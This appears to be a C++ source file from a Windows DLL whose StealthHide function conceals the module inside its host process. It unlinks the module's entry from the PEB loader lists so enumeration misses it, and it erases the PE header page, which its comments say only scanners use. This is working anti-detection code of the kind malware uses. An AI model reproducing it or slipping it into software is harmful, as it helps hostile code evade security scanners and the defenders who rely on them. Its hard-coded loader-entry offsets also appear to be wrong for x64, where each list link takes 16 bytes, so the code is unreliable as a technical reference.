#include "stealth.h"

#include <windows.h>
#include <intrin.h>
#include <cstdint>

// Loader data table entry offsets (x64): the three list links are at +0x00/+0x08/+0x10,
// DllBase at +0x20, BaseDllName UNICODE_STRING at +0x58.
static void UnlinkEntry(uint8_t* entry, unsigned linksOffset) {
    LIST_ENTRY* links = reinterpret_cast<LIST_ENTRY*>(entry + linksOffset);
    LIST_ENTRY* flink = links->Flink;
    LIST_ENTRY* blink = links->Blink;
    if (flink) flink->Blink = blink;
    if (blink) blink->Flink = flink;
    // Self-referencing links keep the entry inert if anyone walks into it.
    links->Flink = links;
    links->Blink = links;
}

void StealthHide() {
    HMODULE self = nullptr;
    GetModuleHandleExW(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
                       GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                       reinterpret_cast<LPCWSTR>(&StealthHide), &self);
    if (!self) return;

    // 1) Unlink from PEB Ldr module lists so module enumeration does not see us.
    const uint8_t* peb = reinterpret_cast<const uint8_t*>(__readgsqword(0x60));
    if (peb) {
        uint8_t* ldr = *reinterpret_cast<uint8_t**>(const_cast<uint8_t*>(peb) + 0x18);
        if (ldr) {
            LIST_ENTRY* head = reinterpret_cast<LIST_ENTRY*>(ldr + 0x10);
            LIST_ENTRY* cur = head->Flink;
            while (cur && cur != head) {
                auto entry = reinterpret_cast<uint8_t*>(cur);
                void* base = *reinterpret_cast<void**>(entry + 0x20);
                if (base == self) {
                    UnlinkEntry(entry, 0x00);
                    UnlinkEntry(entry, 0x08);
                    UnlinkEntry(entry, 0x10);
                    break;
                }
                cur = cur->Flink;
            }
        }
    }

    // 2) Erase the PE header page. The loader has already resolved imports and relocated
    // the image; header bytes are only used by scanners and by DumpBin-style inspection.
    DWORD oldProtect = 0;
    if (VirtualProtect(self, 0x1000, PAGE_READWRITE, &oldProtect)) {
        ZeroMemory(self, 0x1000);
        DWORD ignored = 0;
        VirtualProtect(self, 0x1000, oldProtect, &ignored);
    }
}
